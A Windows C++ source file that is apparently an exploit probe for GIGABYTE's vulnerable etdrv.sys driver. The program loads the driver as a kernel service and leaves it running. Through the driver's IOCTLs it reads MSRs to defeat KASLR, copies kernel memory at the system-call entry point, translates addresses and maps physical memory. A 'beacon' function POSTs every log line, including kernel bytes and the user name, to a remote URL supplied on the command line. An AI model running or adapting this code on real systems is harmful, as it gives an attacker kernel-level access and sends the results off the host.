// language: C++, file: etprobe.cpp, target: Windows x64 (mingw-w64 static, console)
// Targeted probe for GIGABYTE etdrv.sys (\\Device\\ETIO). Static layouts taken from etdrv.sys
// disassembly (image base 0x10000, file sha256 ec254069...):
//   0xc3502580  rdmsr/wrmsr : {u32 op(0=wr,1=rd), u32 msr, u64 value@+8} in=out=16 exactly
//   0xc3502004  map-phys   : {u32 iftype, u32 bus, u64 addr, u32 space, u32 length} -> u64 VA@out+0
//   0xc3502008  unmap view : {u64 va} in>=8
//   0xc3502808  memcpy     : {u64 dst, u64 src, u32 size} (raw kernel memcpy)
//   0xc350280c  MmGetPhysicalAddress : {u64 va} -> u32 pa_lo@out+0
// Logs every line to stdout, beacon, and --out file. Leaves the driver service loaded.
#include <windows.h>
#include <winioctl.h>
#include <winhttp.h>
#include <cstdio>
#include <cstdarg>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>
#include <algorithm>

static std::string g_beacon;
static FILE* g_out = nullptr;

static void BeaconPost(const char* body) {
    if (g_beacon.empty()) return;
    std::wstring w(g_beacon.begin(), g_beacon.end());
    URL_COMPONENTS uc{}; uc.dwStructSize = sizeof(uc);
    wchar_t host[256] = L""; wchar_t path[1024] = L"";
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 1023;
    if (!WinHttpCrackUrl(w.c_str(), (DWORD)w.size(), 0, &uc)) return;
    std::wstring req = path;
    if (uc.lpszExtraInfo && uc.dwExtraInfoLength) req.append(uc.lpszExtraInfo, uc.dwExtraInfoLength);
    if (req.empty()) req = L"/";
    for (int attempt = 0; attempt < 2; attempt++) {
        HINTERNET hS = WinHttpOpen(L"etprobe/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hS) return;
        WinHttpSetTimeouts(hS, 3000, 3000, 3000, 5000);
        HINTERNET hC = WinHttpConnect(hS, host, uc.nPort, 0);
        bool ok = false;
        if (hC) {
            HINTERNET hR = WinHttpOpenRequest(hC, L"POST", req.c_str(), nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
            if (hR) {
                DWORD len = (DWORD)strlen(body);
                if (WinHttpSendRequest(hR, L"Content-Type: text/plain; charset=utf-8\r\n", (DWORD)-1L, (LPVOID)body, len, len, 0) && WinHttpReceiveResponse(hR, nullptr)) ok = true;
                WinHttpCloseHandle(hR);
            }
            WinHttpCloseHandle(hC);
        }
        WinHttpCloseHandle(hS);
        if (ok) return;
        Sleep(150);
    }
}

static void Log(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fputs(buf, stdout); fputs("\n", stdout); fflush(stdout);
    if (g_out) { fputs(buf, g_out); fputs("\n", g_out); fflush(g_out); }
    BeaconPost(buf);
}

static std::string Hex(const uint8_t* p, size_t n) {
    static const char* H = "0123456789abcdef";
    std::string s; s.reserve(n * 3);
    for (size_t i = 0; i < n; i++) { if (i) s += ' '; s += H[p[i] >> 4]; s += H[p[i] & 15]; }
    return s;
}

static const wchar_t* SVC = L"spufme_etprobe2";
static const wchar_t* STAGED = L"C:\\Windows\\Temp\\spufme_etprobe2.sys";

static bool LoadDrv(const std::wstring& src) {
    if (!CopyFileW(src.c_str(), STAGED, FALSE)) {
        DWORD e = GetLastError();
        Log("CopyFile(driver) failed err=%lu (src=%ls)", e, src.c_str());
    }
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) { Log("OpenSCManager err=%lu", GetLastError()); return false; }
    SC_HANDLE h = CreateServiceW(scm, SVC, SVC, SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
                                 SERVICE_ERROR_NORMAL, STAGED, nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!h) {
        DWORD e = GetLastError();
        if (e == ERROR_SERVICE_EXISTS) h = OpenServiceW(scm, SVC, SERVICE_ALL_ACCESS);
        if (!h) { Log("CreateService/OpenService err=%lu", e); CloseServiceHandle(scm); return false; }
    }
    BOOL ok = StartServiceW(h, 0, nullptr);
    DWORD e = GetLastError();
    Log("StartService(%ls) ok=%d err=%lu", SVC, ok ? 1 : 0, ok ? 0 : e);
    CloseServiceHandle(h); CloseServiceHandle(scm);
    return ok != 0 || e == ERROR_SERVICE_ALREADY_RUNNING;
}

#pragma pack(push, 8)
struct MsrPacket { uint32_t op; uint32_t msr; uint64_t value; };
struct MapPacket { uint32_t iftype; uint32_t bus; uint64_t addr; uint32_t space; uint32_t length; };
struct CopyPacket { uint64_t dst; uint64_t src; uint32_t size; uint32_t pad; };
#pragma pack(pop)
static_assert(sizeof(MsrPacket) == 16, "msr packet must be 16 bytes");
static_assert(sizeof(MapPacket) == 24, "map packet must be 24 bytes");
static_assert(sizeof(CopyPacket) == 24, "copy packet must be 24 bytes");

// 0xc3502580: op=1 read path. Input and output lengths must both be exactly 16.
static bool ProbeMsr(HANDLE dev, uint32_t msr, uint64_t& valueOut) {
    MsrPacket in{}; in.op = 1; in.msr = msr; in.value = 0;
    uint8_t out[16]; memset(out, 0xCC, sizeof(out));
    DWORD ret = 0; SetLastError(0);
    BOOL ok = DeviceIoControl(dev, 0xC3502580, &in, sizeof(in), out, sizeof(out), &ret, nullptr);
    DWORD e = GetLastError();
    uint64_t v = 0; memcpy(&v, out + 8, 8);
    Log("MSR rdmsr 0x%08X op=1 in=16 out=16 -> ok=%d err=%lu ret=%lu out=[%s] value=0x%016llX",
        msr, ok ? 1 : 0, e, ret, Hex(out, sizeof(out)).c_str(), (unsigned long long)v);
    valueOut = v;
    return ok != 0;
}

// 0xc3502808: raw memcpy(dst=input[0], src=input[8], size=input[0x10]) in calling context.
static void ProbeCopy(HANDLE dev, const char* label, uint64_t dst, uint64_t src, uint32_t size) {
    CopyPacket in{}; in.dst = dst; in.src = src; in.size = size; in.pad = 0;
    uint8_t out[24]; memset(out, 0xCC, sizeof(out));
    DWORD ret = 0; SetLastError(0);
    BOOL ok = DeviceIoControl(dev, 0xC3502808, &in, sizeof(in), out, sizeof(out), &ret, nullptr);
    DWORD e = GetLastError();
    Log("AUX 0xc3502808 memcpy %s dst=0x%016llX src=0x%016llX size=%u -> ok=%d err=%lu ret=%lu",
        label, (unsigned long long)dst, (unsigned long long)src, size, ok ? 1 : 0, e, ret);
}

// 0xc350280c: MmGetPhysicalAddress(input u64 va); writes low dword of PA, Information=4.
static void ProbeGetPa(HANDLE dev, const char* label, uint64_t va) {
    uint64_t in = va;
    uint8_t out[8]; memset(out, 0xCC, sizeof(out));
    DWORD ret = 0; SetLastError(0);
    BOOL ok = DeviceIoControl(dev, 0xC350280C, &in, sizeof(in), out, sizeof(out), &ret, nullptr);
    DWORD e = GetLastError();
    uint32_t pa = 0; memcpy(&pa, out, 4);
    Log("AUX 0xc350280c MmGetPhysicalAddress %s va=0x%016llX -> ok=%d err=%lu ret=%lu pa_lo=0x%08X",
        label, (unsigned long long)va, ok ? 1 : 0, e, ret, pa);
}

static uint64_t TryMap(HANDLE dev, uint32_t iftype, uint32_t bus, uint64_t addr, uint32_t space, uint32_t len, DWORD& errOut, DWORD& retOut) {
    MapPacket in{}; in.iftype = iftype; in.bus = bus; in.addr = addr; in.space = space; in.length = len;
    uint8_t out[24]; memset(out, 0xCC, sizeof(out));
    DWORD ret = 0; SetLastError(0);
    BOOL ok = DeviceIoControl(dev, 0xC3502004, &in, sizeof(in), out, sizeof(out), &ret, nullptr);
    DWORD e = GetLastError();
    errOut = ok ? 0 : e; retOut = ret;
    uint64_t va = 0; if (ok) memcpy(&va, out, 8);
    return ok ? (va ? va : 1) : 0; // 1 = ok but va==0 (caller logs raw)
}

static void ProbeMapMatrix(HANDLE dev) {
    struct IfaceCand { uint32_t v; const char* n; };
    static const IfaceCand kIfaces[] = {
        {0, "Isa"}, {12, "Internal"}, {4, "PCI"}, {1, "Eisa"}, {16, "ACPI"}, {14, "PnpBus"},
        {13, "PnpISABus"}, {2, "MicroChannel"}, {3, "TurboChannel"}, {11, "ProcessorInternal"},
        {15, "Vmcs"}, {5, "VMEBus"}, {6, "NuBus"}, {7, "PCMCIABus"}, {8, "CBus"}, {9, "MPIBus"}, {10, "MPSABus"}
    };
    uint32_t chosenIf = 0; uint32_t chosenLen = 0; const char* chosenName = "";
    for (uint32_t pass = 0; pass < 2 && !chosenLen; pass++) {
        uint32_t len = pass == 0 ? 0x1000 : 0x10000;
        for (const auto& c : kIfaces) {
            DWORD e = 0, ret = 0;
            uint64_t va = TryMap(dev, c.v, 0, 0x100000ULL, 0, len, e, ret);
            Log("MAPTRY iface=%u(%s) bus=0 addr=0x100000 space=0 len=0x%X -> %s err=%lu ret=%lu va=0x%016llX",
                c.v, c.n, len, va ? "OK" : "FAIL", e, ret, (unsigned long long)va);
            if (va && va != 1) {
                chosenIf = c.v; chosenLen = len; chosenName = c.n;
                // unmap the probe view immediately
                uint64_t uin = va; uint8_t uout[8]; DWORD uret = 0; SetLastError(0);
                BOOL uok = DeviceIoControl(dev, 0xC3502008, &uin, 8, uout, 8, &uret, nullptr);
                Log("UNMAP va=0x%016llX -> ok=%d err=%lu ret=%lu", (unsigned long long)va, uok ? 1 : 0, uok ? 0 : GetLastError(), uret);
                break;
            }
        }
    }
    if (!chosenLen) { Log("MAPRESULT: no interface/length combo accepted; map-phys unusable in this context"); return; }
    Log("MAPRESULT: chosen iface=%u(%s) bus=0 len=0x%X", chosenIf, chosenName, chosenLen);

    // 0x280000 last: MyIoX64 hung on that page previously.
    const uint64_t addrs[] = { 0x100000ULL, 0x1000000ULL, 0x10000000ULL, 0x280000ULL };
    for (uint64_t a : addrs) {
        DWORD e = 0, ret = 0;
        uint64_t va = TryMap(dev, chosenIf, 0, a, 0, chosenLen, e, ret);
        if (!va) { Log("MAP addr=0x%llX len=0x%X -> FAIL err=%lu ret=%lu", (unsigned long long)a, chosenLen, e, ret); continue; }
        if (va == 1) { Log("MAP addr=0x%llX len=0x%X -> OK but out VA=0", (unsigned long long)a, chosenLen); continue; }
        MEMORY_BASIC_INFORMATION mbi{}; SIZE_T q = VirtualQuery((LPCVOID)va, &mbi, sizeof(mbi));
        uint8_t buf[32]; SIZE_T got = 0; memset(buf, 0, sizeof(buf));
        BOOL rd = ReadProcessMemory(GetCurrentProcess(), (LPCVOID)va, buf, sizeof(buf), &got);
        Log("MAP addr=0x%llX len=0x%X -> OK ret=%lu va=0x%016llX vq=%llu state=0x%lX prot=0x%lX rgn=0x%llX rpm=%d got=%llu bytes=[%s]",
            (unsigned long long)a, chosenLen, ret, (unsigned long long)va, (unsigned long long)q,
            q ? mbi.State : 0UL, q ? mbi.Protect : 0UL, q ? (unsigned long long)mbi.RegionSize : 0ULL,
            rd ? 1 : 0, (unsigned long long)got, Hex(buf, got < 32 ? (size_t)got : 32).c_str());
        uint64_t uin = va; uint8_t uout[8]; DWORD uret = 0; SetLastError(0);
        BOOL uok = DeviceIoControl(dev, 0xC3502008, &uin, 8, uout, 8, &uret, nullptr);
        Log("UNMAP addr=0x%llX va=0x%016llX -> ok=%d err=%lu ret=%lu", (unsigned long long)a, (unsigned long long)va, uok ? 1 : 0, uok ? 0 : GetLastError(), uret);
    }
}

static void PrintRamMap() {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"HARDWARE\\RESOURCEMAP\\System Resources\\Physical Memory", 0, KEY_READ, &hk) != ERROR_SUCCESS) {
        Log("RAMMAP: registry value missing"); return;
    }
    DWORD sz = 0, type = 0;
    if (RegQueryValueExW(hk, L".Translated", nullptr, &type, nullptr, &sz) != ERROR_SUCCESS || sz < 32) { RegCloseKey(hk); Log("RAMMAP: .Translated missing sz=%lu", sz); return; }
    std::vector<uint8_t> buf(sz);
    if (RegQueryValueExW(hk, L".Translated", nullptr, &type, buf.data(), &sz) != ERROR_SUCCESS) { RegCloseKey(hk); Log("RAMMAP: read failed"); return; }
    RegCloseKey(hk);
    const uint8_t* p = buf.data(); const uint8_t* end = p + buf.size();
    if (end - p < 4) return;
    uint32_t count = *(const uint32_t*)p; p += 4;
    Log("RAMMAP bytes=%lu descriptors=%u", (unsigned long)sz, count);
    if (count == 0 || count > 64) { Log("RAMMAP: bad count"); return; }
    std::vector<std::pair<uint64_t, uint64_t>> ranges;
    for (uint32_t i = 0; i < count && p + 16 <= end; i++) {
        p += 8;
        if (p + 8 > end) break;
        uint32_t n = *(const uint32_t*)(p + 4); p += 8;
        if (n > 100000) break;
        for (uint32_t j = 0; j < n; j++) {
            if (p + 20 > end) break;
            const uint8_t* d = p; p += 20;
            if (d[0] == 3) { // CmResourceTypeMemory
                uint64_t s = *(const uint64_t*)(d + 4);
                uint32_t l = *(const uint32_t*)(d + 12);
                if (l > 0) ranges.push_back({ s, (uint64_t)l });
            }
        }
    }
    std::sort(ranges.begin(), ranges.end());
    uint64_t total = 0; for (auto& r : ranges) total += r.second;
    Log("RAMMAP ranges=%u totalMB=%llu", (unsigned)ranges.size(), (unsigned long long)(total >> 20));
    for (size_t i = 0; i < ranges.size() && i < 24; i++)
        Log("RAMRANGE 0x%llX-0x%llX (%llu MB)", (unsigned long long)ranges[i].first,
            (unsigned long long)(ranges[i].first + ranges[i].second), (unsigned long long)(ranges[i].second >> 20));
}

static void PrintSmbios() {
    UINT sz = GetSystemFirmwareTable('RSMB', 0, nullptr, 0);
    if (sz <= 8) { Log("RSMB: unavailable sz=%u", sz); return; }
    std::vector<uint8_t> raw(sz);
    UINT got = GetSystemFirmwareTable('RSMB', 0, raw.data(), sz);
    if (got != sz) { Log("RSMB: read failed got=%u sz=%u", got, sz); return; }
    uint32_t len = *(uint32_t*)(raw.data() + 4);
    Log("RSMB: size=%u table_len=%u head=[%s]", sz, len, Hex(raw.data(), 48 < raw.size() ? 48 : raw.size()).c_str());
}

int wmain(int argc, wchar_t** argv) {
    std::wstring drv, outFile, tag = L"et";
    bool skipMap = false, skipMsr = false;
    for (int i = 1; i < argc; i++) {
        std::wstring a = argv[i];
        auto val = [&](const wchar_t* key) -> std::wstring { std::wstring k = key; if (a.rfind(k, 0) == 0) return a.substr(k.size()); return L""; };
        std::wstring v;
        if (!(v = val(L"--driver=")).empty()) drv = v;
        else if (!(v = val(L"--beacon=")).empty()) g_beacon.assign(v.begin(), v.end());
        else if (!(v = val(L"--out=")).empty()) outFile = v;
        else if (!(v = val(L"--tag=")).empty()) tag = v;
        else if (a == L"--skip-map") skipMap = true;
        else if (a == L"--skip-msr") skipMsr = true;
    }
    if (!outFile.empty()) g_out = _wfopen(outFile.c_str(), L"wb");

    wchar_t user[256] = L"?"; DWORD usz = 256; GetUserNameW(user, &usz);
    Log("== etdrv targeted probe tag=%ls user=%ls ==", tag.c_str(), user);

    if (!drv.empty()) {
        if (!LoadDrv(drv)) { Log("driver load failed - abort"); if (g_out) fclose(g_out); return 1; }
    }
    HANDLE dev = CreateFileW(L"\\\\.\\ETIO", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (dev == INVALID_HANDLE_VALUE) {
        dev = CreateFileW(L"\\\\.\\ETIO", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    }
    if (dev == INVALID_HANDLE_VALUE) { Log("open \\\\.\\ETIO failed err=%lu", GetLastError()); if (g_out) fclose(g_out); return 1; }
    Log("opened \\\\.\\ETIO");

    uint64_t lstar = 0;
    if (!skipMsr) {
        ProbeMsr(dev, 0xC0000082, lstar); // IA32_LSTAR
        uint64_t dummy = 0;
        ProbeMsr(dev, 0xC0000081, dummy); // IA32_STAR
        ProbeMsr(dev, 0xC0000083, dummy); // IA32_CSTAR
        ProbeMsr(dev, 0xC0000084, dummy); // IA32_FMASK
        bool canon = lstar >= 0xFFFF800000000000ULL;
        Log("LSTAR=0x%016llX canonical_kernel=%d branch=%s", (unsigned long long)lstar, canon ? 1 : 0,
            lstar == 0 ? "ZERO(no-read)" : (canon ? "KASLR-DEFEATED" : "NONCANONICAL"));
        if (canon) {
            // 0xc3502808 kernel read: copy first 32 bytes at LSTAR (KiSystemCall64 entry) into user buffer
            uint8_t kbuf[32]; memset(kbuf, 0xCC, sizeof(kbuf));
            CopyPacket in{}; in.dst = (uint64_t)(uintptr_t)kbuf; in.src = lstar; in.size = 32;
            uint8_t out[24]; DWORD ret = 0; SetLastError(0);
            BOOL ok = DeviceIoControl(dev, 0xC3502808, &in, sizeof(in), out, sizeof(out), &ret, nullptr);
            DWORD e = GetLastError();
            Log("KREAD LSTAR*32 -> ok=%d err=%lu bytes=[%s]", ok ? 1 : 0, e, Hex(kbuf, 32).c_str());
            ProbeGetPa(dev, "lstar", lstar);
        }
    }

    // 0xc3502808 user->user memcpy sanity
    {
        uint8_t src[16], dst[16];
        for (int i = 0; i < 16; i++) { src[i] = (uint8_t)(0xA0 + i); dst[i] = 0; }
        ProbeCopy(dev, "user->user", (uint64_t)(uintptr_t)dst, (uint64_t)(uintptr_t)src, 16);
        Log("COPYCHECK user->user match=%d dst=[%s]", memcmp(src, dst, 16) == 0 ? 1 : 0, Hex(dst, 16).c_str());
    }
    // 0xc350280c VA->PA sanity on a user buffer
    {
        void* p = VirtualAlloc((LPVOID)0x20000000ULL, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
        if (!p) p = VirtualAlloc(nullptr, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
        if (p) { memset(p, 0x41, 0x1000); ProbeGetPa(dev, "userbuf", (uint64_t)(uintptr_t)p); }
        else Log("VA2PA: VirtualAlloc failed");
    }

    PrintRamMap();
    PrintSmbios();

    if (!skipMap) ProbeMapMatrix(dev);

    Log("== probe done ==");
    CloseHandle(dev);
    if (g_out) fclose(g_out);
    return 0;
}
